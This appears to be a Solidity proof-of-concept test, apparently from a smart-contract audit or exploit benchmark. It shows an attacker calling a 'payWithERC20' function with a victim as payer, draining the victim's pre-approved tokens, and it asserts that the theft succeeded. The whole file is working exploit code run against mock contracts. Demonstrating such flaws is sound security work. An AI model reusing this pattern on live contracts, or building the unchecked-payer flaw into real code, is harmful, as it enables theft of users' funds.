// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L03_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);
    uint256 private constant COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(VICTIM, COST);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), COST);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundAndApproveVictim();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), COST, VICTIM, ATTACKER);

        uint256 victimAfter = mockToken.balanceOf(VICTIM);

        assertEq(victimBefore - victimAfter, COST, "victim not drained");
        assertEq(mockToken.balanceOf(ATTACKER), COST, "attacker did not gain");
    }
}
